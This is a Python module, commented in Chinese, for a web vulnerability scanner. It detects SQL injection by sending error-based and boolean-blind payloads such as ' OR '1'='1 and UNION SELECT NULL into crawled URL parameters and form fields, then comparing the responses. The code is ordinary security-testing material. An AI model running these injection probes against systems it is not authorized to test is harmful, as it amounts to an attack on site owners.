"""
SQL注入检测模块 — 检测基于报错和布尔的SQL注入
"""
import requests
from urllib.parse import urlencode, urlparse, urlunparse, parse_qs


class SQLiDetector:
    # 报错注入 payload（触发数据库报错）
    ERROR_PAYLOADS = [
        "'",
        '"',
        "')",
        "');",
        "' OR '1'='1",
        "1' ORDER BY 100--",
        "1' UNION SELECT NULL--",
        "1' AND (SELECT * FROM (SELECT(SLEEP(0)))a)--",
    ]

    # 布尔盲注 payload（对比 TRUE 和 FALSE 的响应差异）
    BOOLEAN_PAYLOADS = [
        ("1' AND 1=1--", "1' AND 1=2--"),          # 数字/字符型
        ("1 AND 1=1", "1 AND 1=2"),
        ("' OR '1'='1' --", "' OR '1'='2' --"),
    ]

    # 数据库报错关键字（中英文）
    ERROR_KEYWORDS = [
        "sql", "mysql", "syntax error", "unclosed quotation",
        "ora-", "postgresql", "sqlite", "warning",
        "column", "unknown column", "table", "database",
        "在语句", "语法错误", "查询",
        "you have an error in your sql",
    ]

    def __init__(self, timeout=5, delay=0.2):
        self.timeout = timeout
        self.delay = delay
        self.vulnerabilities = []

    def scan(self, pages):
        """对爬虫结果中的所有页面进行SQL注入检测"""
        print(f"\n[*] 开始SQL注入检测，共 {len(pages)} 个页面")
        self.vulnerabilities = []

        for page in pages:
            url = page['url']
            # 1) 检测URL参数
            if '?' in url:
                self._test_url_params(url)

            # 2) 检测表单
            for form in page['forms']:
                self._test_form(form, url)

        print(f"[+] SQL注入检测完成，发现 {len(self.vulnerabilities)} 个疑似漏洞")
        return self.vulnerabilities

    def _test_url_params(self, url):
        """对URL中的每个参数逐一测试"""
        parsed = urlparse(url)
        params = parse_qs(parsed.query, keep_blank_values=True)

        for param_name in params:
            for payload in self.ERROR_PAYLOADS:
                test_url = self._inject_url_param(url, param_name, payload)
                if self._check_error(test_url):
                    self.vulnerabilities.append({
                        'type': 'SQL注入（报错型）',
                        'url': url,
                        'param': param_name,
                        'payload': payload,
                        'method': 'GET',
                        'risk': '高',
                    })
                    break  # 找到一个就停，避免重复报

            # 布尔盲注检测
            for true_p, false_p in self.BOOLEAN_PAYLOADS:
                url_true = self._inject_url_param(url, param_name, true_p)
                url_false = self._inject_url_param(url, param_name, false_p)
                if self._check_boolean(url_true, url_false):
                    self.vulnerabilities.append({
                        'type': 'SQL注入（布尔盲注）',
                        'url': url,
                        'param': param_name,
                        'payload': f"{true_p} / {false_p}",
                        'method': 'GET',
                        'risk': '高',
                    })
                    break

    def _test_form(self, form, page_url):
        """对表单的每个输入字段进行测试"""
        action = form['action']
        method = form['method']

        for inp in form['inputs']:
            if inp['type'] in ('submit', 'button', 'image', 'hidden'):
                continue

            for payload in self.ERROR_PAYLOADS:
                data = {i['name']: 'test' for i in form['inputs']
                        if i['name'] and i['type'] not in ('submit',)}
                data[inp['name']] = payload

                if method == 'get':
                    resp = self._send_get(action, data)
                else:
                    resp = self._send_post(action, data)

                if resp and self._response_has_error(resp.text):
                    self.vulnerabilities.append({
                        'type': 'SQL注入（报错型）',
                        'url': action,
                        'param': inp['name'],
                        'payload': payload,
                        'method': method.upper(),
                        'risk': '高',
                    })
                    break

    def _inject_url_param(self, url, param, payload):
        """将指定的URL参数替换为payload"""
        parsed = urlparse(url)
        params = parse_qs(parsed.query, keep_blank_values=True)
        params[param] = [payload]
        new_query = urlencode(params, doseq=True)
        return urlunparse(parsed._replace(query=new_query))

    def _check_error(self, url):
        """发送请求，检查响应是否包含数据库报错"""
        resp = self._send_get(url)
        return resp and self._response_has_error(resp.text)

    def _check_boolean(self, url_true, url_false):
        """检查两个请求的响应是否有显著差异（布尔盲注特征）"""
        resp_true = self._send_get(url_true)
        resp_false = self._send_get(url_false)
        if not resp_true or not resp_false:
            return False
        # 响应内容差异超过 5% 视为可疑
        len_diff = abs(len(resp_true.text) - len(resp_false.text))
        avg_len = (len(resp_true.text) + len(resp_false.text)) / 2
        return avg_len > 0 and (len_diff / avg_len) > 0.05

    def _response_has_error(self, text):
        """检查响应文本是否包含数据库报错关键字"""
        lower = text.lower()
        return any(kw.lower() in lower for kw in self.ERROR_KEYWORDS)

    def _send_get(self, url, params=None):
        try:
            import time
            time.sleep(self.delay)
            return requests.get(url, params=params, timeout=self.timeout,
                                headers={'User-Agent': 'Mozilla/5.0'})
        except requests.RequestException:
            return None

    def _send_post(self, url, data):
        try:
            import time
            time.sleep(self.delay)
            return requests.post(url, data=data, timeout=self.timeout,
                                 headers={'User-Agent': 'Mozilla/5.0'})
        except requests.RequestException:
            return None
